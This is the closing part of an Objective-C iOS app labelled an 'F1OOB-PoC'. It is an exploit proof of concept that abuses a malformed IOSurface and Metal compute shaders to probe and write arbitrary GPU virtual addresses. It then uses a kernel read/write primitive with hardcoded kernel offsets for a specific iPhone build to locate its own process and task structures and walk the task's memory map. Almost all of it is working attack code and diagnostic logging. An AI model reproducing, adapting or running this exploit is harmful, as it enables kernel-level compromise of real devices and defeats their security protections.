        [re setBytes:&idx length:4 atIndex:2];
        [re dispatchThreadgroups:MTLSizeMake(1,1,1) threadsPerThreadgroup:MTLSizeMake(1,1,1)];
        [re endEncoding];
        [rb commit];
        [rb waitUntilCompleted];
        if (out.contents) memcpy(&back, out.contents, 4);
        L(@"[METAL] FIXED +0x20000 write=0x%08x readback=0x%08x (may be 0/unbacked)",
          marker, back);
    }

    // High-VA probe: the F1 shader argument is a raw 64-bit GPU VA. Test whether
    // TTBAT/firmware VAs are mapped in this context. A fault stops the loop.
    if (prd64) {
        uint64_t targets[] = {
            0x1500000000ULL + 0x1000000ULL,
            0x13400000000ULL,
            0x13400000000ULL + 0x1000ULL,
            0x100000000ULL,
            0x800000000ULL,
            0x1000000000ULL,
        };
        for (int ti = 0; ti < (int)(sizeof(targets)/sizeof(targets[0])); ti++) {
            uint64_t target = targets[ti];
            int64_t d = (int64_t)(target - f1ga);
            L(@"[HIGHVA] target=0x%llx delta=0x%llx", target, (unsigned long long)d);
            id<MTLCommandBuffer> hb = [q commandBuffer];
            id<MTLComputeCommandEncoder> he = [hb computeCommandEncoder];
            [he setComputePipelineState:prd64];
            [he setBuffer:f1buf offset:0 atIndex:0];
            [he setBuffer:out offset:0 atIndex:1];
            [he setBytes:&d length:8 atIndex:2];
            [he dispatchThreadgroups:MTLSizeMake(1,1,1) threadsPerThreadgroup:MTLSizeMake(1,1,1)];
            [he endEncoding];
            [hb commit];
            [hb waitUntilCompleted];
            if (hb.status == MTLCommandBufferStatusError) {
                L(@"[HIGHVA] FAULT target=0x%llx err=%@", target, hb.error);
                break;
            }
            uint64_t hv = 0;
            if (out.contents) memcpy(&hv, out.contents, 8);
            L(@"[HIGHVA] value=0x%llx", (unsigned long long)hv);
        }
    }

    // High-VA write test: read original, write a marker, read back, restore.
    // If the marker persists, the page is writable; if it reads 0, it is a
    // read-only zero page or the write was dropped.
    if (prd64 && pwr64) {
        uint64_t targets[] = {
            0x1501000000ULL,
            0x100000000ULL,
            0x13400000000ULL + 0x8000ULL,
        };
        for (int ti = 0; ti < (int)(sizeof(targets)/sizeof(targets[0])); ti++) {
            uint64_t target = targets[ti];
            int64_t d = (int64_t)(target - f1ga);
            uint64_t orig = 0;
            L(@"[HIGHVA-W] target=0x%llx delta=0x%llx", target, (unsigned long long)d);

            id<MTLCommandBuffer> rb0 = [q commandBuffer];
            id<MTLComputeCommandEncoder> re0 = [rb0 computeCommandEncoder];
            [re0 setComputePipelineState:prd64];
            [re0 setBuffer:f1buf offset:0 atIndex:0];
            [re0 setBuffer:out offset:0 atIndex:1];
            [re0 setBytes:&d length:8 atIndex:2];
            [re0 dispatchThreadgroups:MTLSizeMake(1,1,1) threadsPerThreadgroup:MTLSizeMake(1,1,1)];
            [re0 endEncoding];
            [rb0 commit];
            [rb0 waitUntilCompleted];
            if (rb0.status == MTLCommandBufferStatusError) {
                L(@"[HIGHVA-W] READ FAULT err=%@", rb0.error);
                break;
            }
            if (out.contents) memcpy(&orig, out.contents, 8);

            uint64_t marker = 0x4142434445464748ULL;
            id<MTLCommandBuffer> wb2 = [q commandBuffer];
            id<MTLComputeCommandEncoder> we2 = [wb2 computeCommandEncoder];
            [we2 setComputePipelineState:pwr64];
            [we2 setBuffer:f1buf offset:0 atIndex:0];
            [we2 setBytes:&d length:8 atIndex:1];
            [we2 setBytes:&marker length:8 atIndex:2];
            [we2 dispatchThreadgroups:MTLSizeMake(1,1,1) threadsPerThreadgroup:MTLSizeMake(1,1,1)];
            [we2 endEncoding];
            [wb2 commit];
            [wb2 waitUntilCompleted];
            if (wb2.status == MTLCommandBufferStatusError) {
                L(@"[HIGHVA-W] WRITE FAULT err=%@", wb2.error);
                break;
            }

            uint64_t back = 0;
            id<MTLCommandBuffer> rb2 = [q commandBuffer];
            id<MTLComputeCommandEncoder> re2 = [rb2 computeCommandEncoder];
            [re2 setComputePipelineState:prd64];
            [re2 setBuffer:f1buf offset:0 atIndex:0];
            [re2 setBuffer:out offset:0 atIndex:1];
            [re2 setBytes:&d length:8 atIndex:2];
            [re2 dispatchThreadgroups:MTLSizeMake(1,1,1) threadsPerThreadgroup:MTLSizeMake(1,1,1)];
            [re2 endEncoding];
            [rb2 commit];
            [rb2 waitUntilCompleted];
            if (out.contents) memcpy(&back, out.contents, 8);
            L(@"[HIGHVA-W] orig=0x%llx marker=0x%llx back=0x%llx writable=%s",
              (unsigned long long)orig, (unsigned long long)marker,
              (unsigned long long)back, (back == marker) ? "YES" : "no");

            // Restore original value.
            id<MTLCommandBuffer> ob2 = [q commandBuffer];
            id<MTLComputeCommandEncoder> oe2 = [ob2 computeCommandEncoder];
            [oe2 setComputePipelineState:pwr64];
            [oe2 setBuffer:f1buf offset:0 atIndex:0];
            [oe2 setBytes:&d length:8 atIndex:1];
            [oe2 setBytes:&orig length:8 atIndex:2];
            [oe2 dispatchThreadgroups:MTLSizeMake(1,1,1) threadsPerThreadgroup:MTLSizeMake(1,1,1)];
            [oe2 endEncoding];
            [ob2 commit];
            [ob2 waitUntilCompleted];
            L(@"[HIGHVA-W] restore status=%lu err=%@", (unsigned long)ob2.status, ob2.error);
        }
    }

    L(@"[METAL] done");
}

// ================= Terminus KRW probe (stage 4 / 5 / 6) =================
// iPhone14,2 24B119, kernelcache sha256 eca347bf...5561, static layout:
//   task->map         = task + 0x28   (ptrauth-signed; low 56 bits are the VA)
//   task->task_proc_ro= task + 0x3c8   (NOT the map: proc_ro->pr_task == task)
//   proc->p_proc_ro   = proc + 0x18   ; proc_ro->pr_task = proc_ro + 0x08
//   vm_map hdr        = map + 0x0     ; hdr.links.next = map + 0x0 (lara DB)
//   vm_map hdr.nentries= map + 0x28   ; page_shift = map+0x2c ; lock = map+0x30
//   vm_map_entry      : next +0x08, start +0x10, end +0x18, object +0x28
#define KRW_TASK_MAP_OFF       0x28ULL
#define KRW_TASK_PROC_RO_OFF   0x3c8ULL
#define KRW_PROC_PROC_RO_OFF   0x18ULL
#define KRW_PROC_RO_TASK_OFF   0x08ULL
#define KRW_PROC_PID_OFF       0x60ULL
#define KRW_SOCKET_PID_HASH_DESCRIPTOR 0xfffffff00adf42d8ULL

#define MAP_HDR_LINKS_OFF 0x00ULL
#define VME_START_OFF     0x10ULL
#define VME_END_OFF       0x18ULL
#define VME_OBJECT_OFF    0x28ULL
#define VME_NEXT_OFF      0x08ULL

static BOOL krw_is_kptr(uint64_t v) {
    return v >= 0xfffffff000000000ULL;
}

// Same hash loop krw.m uses to find the caller's struct proc.
static uint32_t krw_socket_pid_hash(uint32_t pid) {
    pid ^= pid >> 16;
    pid *= 0x7feb352dU;
    pid ^= pid >> 15;
    pid *= 0x846ca68bU;
    pid ^= pid >> 16;
    return pid;
}

static uint64_t current_task_via_krw(uint64_t slide) {
    uint64_t desc = 0;
    if (krw_kreadbuf(KRW_SOCKET_PID_HASH_DESCRIPTOR + slide, &desc, 8) != KRWStatusOK) {
        L(@"[KRW] pid-hash descriptor read failed: %@", krw_last_error());
        return 0;
    }
    unsigned shift = (unsigned)((desc >> 48) & 0xff);
    if (shift < 32 || shift > 63) {
        L(@"[KRW] pid-hash descriptor shift invalid: desc=0x%llx shift=%u", desc, shift);
        return 0;
    }
    uint64_t mask = UINT64_MAX >> shift;
    uint64_t hashTable = desc | 0x00ff000000000000ULL;
    uint64_t index = krw_socket_pid_hash((uint32_t)getpid()) & mask;
    if (mask < 7 || mask > UINT32_MAX || (mask & (mask + 1)) != 0 ||
        index + 5 > mask) {
        L(@"[KRW] pid hash geometry invalid mask=0x%llx index=0x%llx", mask, index);
        return 0;
    }
    uint64_t link = 0;
    if (krw_kreadbuf(hashTable + index * 8, &link, 8) != KRWStatusOK) {
        L(@"[KRW] pid hash bucket read failed: %@", krw_last_error());
        return 0;
    }
    uint64_t proc = 0;
    for (unsigned depth = 0; depth < 16 && link; depth++) {
        uint64_t pidWord = 0;
        if (krw_kreadbuf(link - 0x40, &pidWord, 4) != KRWStatusOK) break;
        if ((uint32_t)pidWord == (uint32_t)getpid()) {
            proc = link - 0xa0;
            break;
        }
        uint64_t next = 0;
        if (krw_kreadbuf(link, &next, 8) != KRWStatusOK) break;
        link = next;
    }
    if (!proc) {
        L(@"[KRW] pid %d absent from its hash bucket", getpid());
        return 0;
    }
    uint64_t procRO = 0, task = 0;
    if (krw_kreadbuf(proc + KRW_PROC_PROC_RO_OFF, &procRO, 8) != KRWStatusOK ||
        krw_kreadbuf(procRO + KRW_PROC_RO_TASK_OFF, &task, 8) != KRWStatusOK) {
        L(@"[KRW] proc->ro->task read failed: %@", krw_last_error());
        return 0;
    }
    L(@"[KRW] pid=%d proc=0x%llx proc_ro=0x%llx task=0x%llx",
      getpid(), proc, procRO, task);
    return task;
}

// Print the profile name KRWTargetProfileName() actually returns for this
// device/build, so the kernelcache file name can be matched exactly.
static void krw_log_profile_name(void) {
    struct utsname un;
    uname(&un);
    char build[64] = {0};
    size_t len = sizeof(build);
    if (sysctlbyname("kern.osversion", build, &len, NULL, 0) != 0) build[0] = 0;
    const KRWTargetProfile *p = KRWTargetProfileFind(@(un.machine), @(build));
    L(@"[KRW] profileName=%@ machine=%s build=%s expectedFile=kernelcache.%@.im4p",
      p ? KRWTargetProfileName(p) : @"<none>", un.machine, build,
      p ? KRWTargetProfileName(p) : @"<none>");
}

static void krw_probe_target(uint64_t target_va) {
    L(@"[KRW] probe start target=0x%llx", target_va);
    krw_log_profile_name();
    if (krw_init(NULL) != KRWStatusOK) {
        L(@"[KRW] init failed: %@", krw_last_error());
        return;
    }
    KRWInfo info = krw_info();
    L(@"[KRW] base=0x%llx slide=0x%llx", info.kernelBase, info.kernelSlide);

    uint64_t task = current_task_via_krw(info.kernelSlide);
    if (!task) { krw_deinit(); return; }

    uint64_t map = 0;
    if (krw_kreadbuf(task + KRW_TASK_MAP_OFF, &map, 8) != KRWStatusOK ||
        !krw_is_kptr(map)) {
        L(@"[KRW] task->map read failed raw=0x%llx: %@", map, krw_last_error());
        krw_deinit();
        return;
    }
    L(@"[KRW] task=0x%llx map=0x%llx", task, map);

    // hdr.links.next per offsets DB is map+0; fall back to map+8 if that slot
    // does not hold a kernel pointer.
    uint64_t linkOff = MAP_HDR_LINKS_OFF;
    uint64_t head = 0;
    krw_kreadbuf(map + linkOff, &head, 8);
    if (!krw_is_kptr(head)) {
        uint64_t alt = 0;
        krw_kreadbuf(map + 0x8, &alt, 8);
        if (krw_is_kptr(alt)) { linkOff = 0x8; head = alt; }
    }
    L(@"[KRW] map hdr.links.next@+0x%llx = 0x%llx", linkOff, head);

    uint64_t entry = head;
    for (int i = 0; i < 100000 && krw_is_kptr(entry); i++) {
        if (entry == map + linkOff) break;
        uint64_t start = 0, end = 0, obj = 0;
        krw_kreadbuf(entry + VME_START_OFF, &start, 8);
        krw_kreadbuf(entry + VME_END_OFF, &end, 8);
        if (start <= target_va && target_va < end) {
            krw_kreadbuf(entry + VME_OBJECT_OFF, &obj, 8);
            L(@"[KRW] entry=0x%llx start=0x%llx end=0x%llx vme_object=0x%llx",
              entry, start, end, obj);
            if (krw_is_kptr(obj)) {
                uint64_t w[8] = {0};
                krw_kreadbuf(obj, w, sizeof(w));
                L(@"[KRW] vm_object[0..7]=%llx %llx %llx %llx %llx %llx %llx %llx",
                  w[0], w[1], w[2], w[3], w[4], w[5], w[6], w[7]);
            }
            break;
        }
        uint64_t next = 0;
        krw_kreadbuf(entry + VME_NEXT_OFF, &next, 8);
        entry = next;
    }
    krw_deinit();
}

static void run(void) {
    struct utsname un;
    uname(&un);
    L(@"=== F1OOB-PoC start ===");
    L(@"device=%s version=%s", un.machine, un.version);

    io_service_t svc = IOServiceGetMatchingService(0 /* kIOMainPortDefault (iOS 15+) replaced by 0 */,
                                                   IOServiceMatching("IOSurfaceRoot"));
    if (!svc) { L(@"[F1] no IOSurfaceRoot"); return; }
    io_connect_t conn = 0;
    kern_return_t kr = IOServiceOpen(svc, mach_task_self(), 0, &conn);
    IOObjectRelease(svc);
    L(@"[F1] IOSurfaceRoot open=0x%x conn=0x%x", kr, conn);
    if (kr != KERN_SUCCESS) return;

    uint32_t ctrl_sid = create_surface(conn, normal_xml(), "CTRL");
    uint32_t sid = create_surface(conn, f1_xml(), "F1");
    if (!sid) { L(@"[F1] F1 surface rejected"); IOServiceClose(conn); return; }

    IOSurfaceRef surf = IOSurfaceLookup(sid);
    if (!surf) { L(@"[F1] IOSurfaceLookup(%u) failed", sid); IOServiceClose(conn); return; }
    void *base = IOSurfaceGetBaseAddress(surf);
    size_t alloc = IOSurfaceGetAllocSize(surf);
    L(@"[F1] id=%u base=%p alloc=0x%zx planes=%zu",
      sid, base, alloc, IOSurfaceGetPlaneCount(surf));
    if (base) {
        size_t planes = IOSurfaceGetPlaneCount(surf);
        for (size_t i = 0; i < planes && i < 4; i++) {
            void *pb = IOSurfaceGetBaseAddressOfPlane(surf, i);
            L(@"[F1] plane[%zu] base=%p bpr=%zu h=%zu", i, pb,
              IOSurfaceGetBytesPerRowOfPlane(surf, i),
              IOSurfaceGetHeightOfPlane(surf, i));
        }
    }

    accel_probe(surf);

    IOSurfaceRef ios_victims[32];
    int ivc = create_iosurface_victims(ios_victims, 32);

    uint64_t agx_span = 0;
    io_connect_t agx_conn = 0;
    uint64_t agx_va = agx_map(sid, &agx_span, &agx_conn);

    krw_probe_target(g_agx_out10 ? g_agx_out10 : agx_va);
    metal_cross_object_write(surf, agx_va, agx_span);

    void *mp = malloc(0x400);
    if (mp) {
        memset(mp, 0x41, 0x400);
        fingerprint("malloc", (mach_vm_address_t)mp);
        free(mp);
    }
    NSDictionary *probe_props = @{
        @"IOSurfaceWidth": @64,
        @"IOSurfaceHeight": @64,
        @"IOSurfaceBytesPerElement": @4,
        @"IOSurfacePixelFormat": @0x42475241,
        @"IOSurfaceAllocSize": @0x10000
    };
    IOSurfaceRef probe_surf = IOSurfaceCreate((__bridge CFDictionaryRef)probe_props);
    if (probe_surf) {
        void *pb = IOSurfaceGetBaseAddress(probe_surf);
        fingerprint("iosurface", (mach_vm_address_t)pb);
        CFRelease(probe_surf);
    }

    if (agx_conn) IOServiceClose(agx_conn);
    for (int i = 0; i < ivc; i++) CFRelease(ios_victims[i]);
    CFRelease(surf);
    (void)ctrl_sid;
    IOServiceClose(conn);
    L(@"=== F1OOB-PoC done ===");
}

@interface AppDelegate : UIResponder <UIApplicationDelegate>
@property (nonatomic, strong) UIWindow *window;
@property (nonatomic, strong) UITextView *tv;
@end

@implementation AppDelegate
- (BOOL)application:(UIApplication *)app didFinishLaunchingWithOptions:(NSDictionary *)opts {
    gLog = [NSMutableString new];
    NSString *docs = [NSHomeDirectory() stringByAppendingPathComponent:@"Documents"];
    gDir = [docs stringByAppendingPathComponent:@"F1OOB-PoC"];
    [[NSFileManager defaultManager] createDirectoryAtPath:gDir
                              withIntermediateDirectories:YES
                                               attributes:nil
                                                    error:nil];
    NSDateFormatter *df = [NSDateFormatter new];
    df.dateFormat = @"yyyyMMdd-HHmmss";
    gLogPath = [gDir stringByAppendingPathComponent:
                [NSString stringWithFormat:@"run-%@.log", [df stringFromDate:[NSDate date]]]];
    [gLog writeToFile:gLogPath atomically:YES encoding:NSUTF8StringEncoding error:nil];
    [gLog writeToFile:[gDir stringByAppendingPathComponent:@"latest.log"]
            atomically:YES encoding:NSUTF8StringEncoding error:nil];

    self.window = [[UIWindow alloc] initWithFrame:[UIScreen mainScreen].bounds];
    UIViewController *vc = [UIViewController new];
    self.tv = [[UITextView alloc] initWithFrame:vc.view.bounds];
    self.tv.editable = NO;
    self.tv.font = [UIFont monospacedSystemFontOfSize:10 weight:UIFontWeightRegular];
    [vc.view addSubview:self.tv];
    self.window.rootViewController = vc;
    [self.window makeKeyAndVisible];

    dispatch_after(dispatch_time(DISPATCH_TIME_NOW, (int64_t)(0.6 * NSEC_PER_SEC)),
                   dispatch_get_main_queue(), ^{
        dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
            @autoreleasepool { run(); }
            dispatch_async(dispatch_get_main_queue(), ^{
                pthread_mutex_lock(&gLock);
                self.tv.text = [gLog copy];
                pthread_mutex_unlock(&gLock);
            });
        });
    });
    return YES;
}
@end

int main(int argc, char **argv) {
    @autoreleasepool {
        return UIApplicationMain(argc, argv, nil, NSStringFromClass([AppDelegate class]));
    }
}
